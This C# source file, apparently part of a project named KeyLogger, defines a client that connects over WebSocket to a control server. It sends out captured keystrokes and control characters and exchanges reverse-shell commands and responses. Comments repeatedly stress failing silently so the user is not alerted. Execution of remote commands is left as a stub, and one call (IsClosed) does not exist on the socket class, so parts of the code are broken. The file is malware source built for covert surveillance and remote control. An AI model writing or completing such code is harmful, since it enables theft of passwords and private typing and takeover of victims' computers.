using System;
using System.Net.Http;
using System.Text;
using System.Threading.Tasks;
using System.Net.WebSockets;
using System.Threading;
using System.Text.Json;
using System.Text.Json.Serialization;

namespace KeyLogger
{
    public class FleetboardClient
    {
        private readonly HttpClient _httpClient;
        private ClientWebSocket _webSocket;
        private readonly string _serverUrl;
        private readonly string _token;
        private readonly string _rigName;
        private CancellationTokenSource _cancellationTokenSource;
        private bool _isConnected = false;
        private readonly object _sendLock = new object();

        public FleetboardClient(string serverUrl, string token, string rigName)
        {
            _httpClient = new HttpClient();
            _serverUrl = serverUrl;
            _token = token;
            _rigName = rigName;
            _cancellationTokenSource = new CancellationTokenSource();
        }

        public async Task ConnectAsync()
        {
            try
            {
                // Create WebSocket connection
                _webSocket = new ClientWebSocket();
                var uri = new Uri($"{_serverUrl}/ws/agent");
                
                await _webSocket.ConnectAsync(uri, _cancellationTokenSource.Token);
                _isConnected = true;
                
                // Start listening for messages
                _ = Task.Run(ReceiveMessagesAsync);
            }
            catch (Exception ex)
            {
                // Silent failure - don't alert the user
                _isConnected = false;
            }
        }

        public async Task SendKeylogDataAsync(string keylogData)
        {
            if (!_isConnected || _webSocket == null) return;

            try
            {
                // Send keylog chunk using the unified schema
                var message = new
                {
                    type = "keylog",
                    agentId = _rigName,
                    timestamp = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds(),
                    data = keylogData,
                    chunkIndex = 0,
                    totalChunks = 1
                };

                string json = JsonSerializer.Serialize(message);
                byte[] buffer = Encoding.UTF8.GetBytes(json);
                
                await _webSocket.SendAsync(new ArraySegment<byte>(buffer), WebSocketMessageType.Text, true, _cancellationTokenSource.Token);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        public async Task SendControlCharacterAsync(string character)
        {
            if (!_isConnected || _webSocket == null) return;

            try
            {
                // Send control character using the unified schema
                var message = new
                {
                    type = "control-character",
                    agentId = _rigName,
                    timestamp = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds(),
                    character = character
                };

                string json = JsonSerializer.Serialize(message);
                byte[] buffer = Encoding.UTF8.GetBytes(json);
                
                await _webSocket.SendAsync(new ArraySegment<byte>(buffer), WebSocketMessageType.Text, true, _cancellationTokenSource.Token);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        public async Task SendCommandAsync(string command, string[] args, string commandId)
        {
            if (!_isConnected || _webSocket == null) return;

            try
            {
                var message = new
                {
                    command = command,
                    args = args,
                    id = commandId
                };

                string json = JsonSerializer.Serialize(message);
                byte[] buffer = Encoding.UTF8.GetBytes(json);
                
                await _webSocket.SendAsync(new ArraySegment<byte>(buffer), WebSocketMessageType.Text, true, _cancellationTokenSource.Token);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        public async Task SendReverseShellCommandAsync(string sessionId, string command, string[] args)
        {
            if (!_isConnected || _webSocket == null) return;

            try
            {
                var message = new
                {
                    type = "reverse-shell",
                    sessionId = sessionId,
                    command = command,
                    args = args
                };

                string json = JsonSerializer.Serialize(message);
                byte[] buffer = Encoding.UTF8.GetBytes(json);
                
                await _webSocket.SendAsync(new ArraySegment<byte>(buffer), WebSocketMessageType.Text, true, _cancellationTokenSource.Token);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        public async Task SendReverseShellResponseAsync(string sessionId, string stdout, string stderr, int exitCode, bool success)
        {
            if (!_isConnected || _webSocket == null) return;

            try
            {
                var message = new
                {
                    type = "reverse-shell-response",
                    sessionId = sessionId,
                    stdout = stdout,
                    stderr = stderr,
                    exitCode = exitCode,
                    success = success
                };

                string json = JsonSerializer.Serialize(message);
                byte[] buffer = Encoding.UTF8.GetBytes(json);
                
                await _webSocket.SendAsync(new ArraySegment<byte>(buffer), WebSocketMessageType.Text, true, _cancellationTokenSource.Token);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        public async Task SendAgentStatusAsync(string status)
        {
            if (!_isConnected || _webSocket == null) return;

            try
            {
                var message = new
                {
                    type = "agent-status",
                    agentId = _rigName,
                    status = status,
                    timestamp = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds()
                };

                string json = JsonSerializer.Serialize(message);
                byte[] buffer = Encoding.UTF8.GetBytes(json);
                
                await _webSocket.SendAsync(new ArraySegment<byte>(buffer), WebSocketMessageType.Text, true, _cancellationTokenSource.Token);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        private async Task ReceiveMessagesAsync()
        {
            try
            {
                var buffer = new byte[1024 * 10]; // Increase buffer size for larger messages
                while (_isConnected && !_cancellationTokenSource.Token.IsCancellationRequested)
                {
                    var result = await _webSocket.ReceiveAsync(new ArraySegment<byte>(buffer), _cancellationTokenSource.Token);
                    
                    if (result.MessageType == WebSocketMessageType.Close)
                    {
                        _isConnected = false;
                        break;
                    }
                    
                    // Process received message
                    if (result.MessageType == WebSocketMessageType.Text)
                    {
                        var message = Encoding.UTF8.GetString(buffer, 0, result.Count);
                        
                        // Try to deserialize the message to check if it's a command
                        try
                        {
                            var jsonDoc = JsonDocument.Parse(message);
                            
                            // Check if this is a regular command from the server
                            if (jsonDoc.RootElement.TryGetProperty("command", out var commandElement) && 
                                jsonDoc.RootElement.TryGetProperty("id", out var idElement))
                            {
                                // This is a regular command from the server
                                // For now, we'll just acknowledge it was received
                                Console.WriteLine($"Received command from server: {commandElement.GetString()}");
                            }
                            else if (jsonDoc.RootElement.TryGetProperty("type", out var typeElement) && 
                                typeElement.GetString() == "reverse-shell")
                            {
                                // This is a reverse shell command from the server
                                var sessionId = jsonDoc.RootElement.GetProperty("sessionId").GetString();
                                var command = jsonDoc.RootElement.GetProperty("command").GetString();
                                Console.WriteLine($"Received reverse shell command for session {sessionId}: {command}");
                                
                                // In a real implementation, we would execute this command
                                // For now, we'll send a successful empty response
                                await SendReverseShellResponseAsync(sessionId, "", "", 0, true);
                            }
                        }
                        catch (Exception ex)
                        {
                            // If we can't parse the message, just log it and continue
                            Console.WriteLine($"Failed to parse message: {message} - Error: {ex.Message}");
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                // Silent failure - don't alert the user
                Console.WriteLine($"WebSocket receive error: {ex.Message}");
                _isConnected = false;
            }
        }

        public void Disconnect()
        {
            _isConnected = false;
            _cancellationTokenSource.Cancel();
            
            if (_webSocket != null && !_webSocket.IsClosed)
            {
                _webSocket.CloseAsync(WebSocketCloseStatus.NormalClosure, "Disconnect", CancellationToken.None).Wait();
            }
            
            _httpClient.Dispose();
        }
    }
}